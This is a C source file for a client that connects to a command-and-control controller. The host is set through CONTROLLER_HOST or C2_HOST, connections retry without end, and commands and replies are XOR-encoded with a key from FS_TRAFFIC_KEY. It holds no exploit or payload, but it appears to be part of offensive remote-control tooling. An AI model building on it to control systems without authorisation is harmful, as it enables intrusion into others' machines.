#define _POSIX_C_SOURCE 200809L

#include "client.h"
#include "xor.h"

#include <arpa/inet.h>
#include <errno.h>
#include <limits.h>
#include <netinet/in.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

/** Environment override for operator host. */
#define CONTROLLER_HOST_ENV "CONTROLLER_HOST"
/** Alternate environment override for operator host. */
#define CONTROLLER_C2_HOST_ENV "C2_HOST"
/** Environment override for operator port. */
#define CONTROLLER_PORT_ENV "CONTROLLER_PORT"
/** Maximum host string length including NUL. */
#define CONTROLLER_HOST_MAX 255U
/** Receive chunk size. */
#define CONTROLLER_RECV_MAX 4096U

static int send_flags(void) {
#ifdef MSG_NOSIGNAL
    return MSG_NOSIGNAL;
#else
    return 0;
#endif
}

static void controller_sleep_ms(unsigned int ms) {
    struct timespec req = {0};
    req.tv_sec = (time_t)(ms / 1000U);
    req.tv_nsec = (long)((ms % 1000U) * 1000000U);
    (void)nanosleep(&req, NULL);
}

static unsigned int controller_port(void) {
    const char *text = getenv(CONTROLLER_PORT_ENV);
    if (text == NULL || text[0] == '\0') {
        return CONTROLLER_PORT_DEFAULT;
    }

    errno = 0;
    char *end = NULL;
    const long value = strtol(text, &end, 10);
    if (errno != 0 || end == text || *end != '\0' || value < 1L ||
        value > (long)CONTROLLER_PORT_MAX) {
        return CONTROLLER_PORT_DEFAULT;
    }

    return (unsigned int)value;
}

static void controller_host(char *out, size_t out_len) {
    const char *host = getenv(CONTROLLER_HOST_ENV);
    if (host == NULL || host[0] == '\0') {
        host = getenv(CONTROLLER_C2_HOST_ENV);
    }
    if (host == NULL || host[0] == '\0') {
        host = CONTROLLER_HOST_DEFAULT;
    }

    if (snprintf(out, out_len, "%s", host) >= (int)out_len) {
        (void)snprintf(out, out_len, "%s", CONTROLLER_HOST_DEFAULT);
    }
}

static bool send_all(int socket_fd, const char *data, size_t length) {
    if (socket_fd < 0 || (length > 0U && data == NULL)) {
        return false;
    }

    size_t sent = 0U;
    while (sent < length) {
        const size_t remaining = length - sent;
        const int chunk = remaining > (size_t)INT_MAX ? INT_MAX : (int)remaining;
        const ssize_t result = send(socket_fd, data + sent, (size_t)chunk, send_flags());
        if (result <= 0) {
            return false;
        }
        sent += (size_t)result;
    }

    return true;
}

static bool recv_all(int socket_fd, char *out, size_t out_len, size_t *received_len) {
    if (socket_fd < 0 || out == NULL || out_len == 0U) {
        return false;
    }

    memset(out, 0, out_len);
    size_t used = 0U;

    while (used + 1U < out_len) {
        const size_t remaining = out_len - used - 1U;
        const int chunk = remaining > (size_t)INT_MAX ? INT_MAX : (int)remaining;
        const ssize_t n = recv(socket_fd, out + used, (size_t)chunk, 0);
        if (n < 0) {
            return false;
        }
        if (n == 0) {
            break;
        }
        used += (size_t)n;
        out[used] = '\0';
    }

    if (received_len != NULL) {
        *received_len = used;
    }
    return true;
}

void controller_xor(char *data, size_t length) {
    const char *env = getenv("FS_TRAFFIC_KEY");
    if (env == NULL || env[0] == '\0' || length == 0U) {
        return;
    }

    const size_t key_len = strlen(env);
    const size_t copy = key_len > CONTROLLER_KEY_MAX ? CONTROLLER_KEY_MAX : key_len;

    unsigned char key[CONTROLLER_KEY_MAX];
    memcpy(key, env, copy);
    (void)xor_transform((const uint8_t *)data, (uint8_t *)data, length, key, copy);
}

int connect_to_server(void) {
    const int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        return -1;
    }

    char host[CONTROLLER_HOST_MAX] = {0};
    controller_host(host, sizeof(host));

    struct sockaddr_in server = {0};
    server.sin_family = AF_INET;
    server.sin_port = htons((in_port_t)controller_port());

    if (inet_pton(AF_INET, host, &server.sin_addr) != 1) {
        close(sock);
        return -1;
    }

    if (connect(sock, (const struct sockaddr *)&server, sizeof(server)) < 0) {
        close(sock);
        return -1;
    }

    return sock;
}

int controller_connect_retry(void) {
    for (;;) {
        const int sock = connect_to_server();
        if (sock >= 0) {
            return sock;
        }
        controller_sleep_ms(CONTROLLER_CONNECT_RETRY_MS);
    }
}

int send_command(const char *cmd, char *response_out, size_t response_len) {
    if (cmd == NULL || response_out == NULL || response_len == 0U) {
        return -1;
    }

    response_out[0] = '\0';
    const int sock = controller_connect_retry();

    const size_t cmd_len = strlen(cmd);
    if (cmd_len >= (size_t)CONTROLLER_RECV_MAX) {
        close(sock);
        return -1;
    }
    char enc[CONTROLLER_RECV_MAX];
    memcpy(enc, cmd, cmd_len);
    controller_xor(enc, cmd_len);

    if (!send_all(sock, enc, cmd_len)) {
        close(sock);
        return -1;
    }

    size_t received_len = 0U;
    const bool received = recv_all(sock, response_out, response_len, &received_len);
    close(sock);

    if (received) {
        controller_xor(response_out, received_len);
    }
    return received ? 0 : -1;
}
